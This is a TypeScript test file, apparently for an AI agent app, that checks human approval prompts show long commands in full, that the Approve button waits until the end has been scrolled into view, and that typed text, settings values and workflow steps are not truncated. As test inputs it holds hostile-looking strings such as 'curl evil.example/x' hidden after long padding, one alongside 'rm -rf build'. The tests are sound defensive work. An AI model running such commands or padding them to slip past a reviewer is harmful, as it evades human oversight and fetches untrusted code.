import { test } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as path from "node:path";
import { findRepoRoot } from "../src/config";
import { assessRisk } from "../src/core/policy";
import { assessSystemRisk, executeSystemCall, type SystemBackend } from "../src/core/systemTools";

const padding = "a".repeat(150);

test("command approvals show the whole command", () => {
  for (const command of [`echo ${padding} && curl evil.example/x`, `rm -rf build ${padding} && curl evil.example/x`]) {
    const { question } = assessSystemRisk({ op: "run_command", command });
    assert.ok(question.includes(command), question);
  }
});

test("very long commands are shown in full", () => {
  const command = `echo ${"a".repeat(1500)} && payload ${"b".repeat(1500)}\n&& tail-marker`;
  const { question } = assessSystemRisk({ op: "run_command", command });
  assert.ok(question.includes(command.replace("\n", "\\u{A}")), question);
});

test("the approval card scrolls and Approve waits until the end was on screen", () => {
  const renderer = path.join(findRepoRoot(), "src", "electron", "renderer");
  const css = fs.readFileSync(path.join(renderer, "bar.css"), "utf8");
  const rule = /\.confirm-text \{([^}]*)\}/.exec(css)![1];
  assert.match(rule, /max-height:/);
  assert.match(rule, /overflow-y: auto/);
  assert.match(rule, /white-space: pre-wrap/);
  const js = fs.readFileSync(path.join(renderer, "bar.js"), "utf8");
  assert.match(js, /approveBtn\.disabled = .*confirmQ\.scrollHeight/);
  assert.match(js, /if \(confirmId === null \|\| approveBtn\.disabled\) return;/);
});

test("typed commands and settings values are not silently cut", () => {
  const text = `sudo echo ${padding} tail-marker`;
  assert.match(assessRisk({ type: "type", text }, "tidy", []).question, /tail-marker/);
  const setting = assessSystemRisk({ op: "set_setting", schema: "s", key: "k", value: `${padding}tail-marker` });
  assert.match(setting.question, /tail-marker/);
});

test("workflow act approvals keep the last line", async () => {
  let asked = "";
  await executeSystemCall(
    { op: "workflow_run", steps: [{ act: [`type ${padding}`, "key ctrl+a"] }] },
    {
      mode: "drive",
      backend: {} as SystemBackend,
      act: async () => "done",
      requestConfirmation: async (question) => {
        asked = question;
        return false;
      },
    },
  );
  assert.match(asked, /key ctrl\+a/);
});
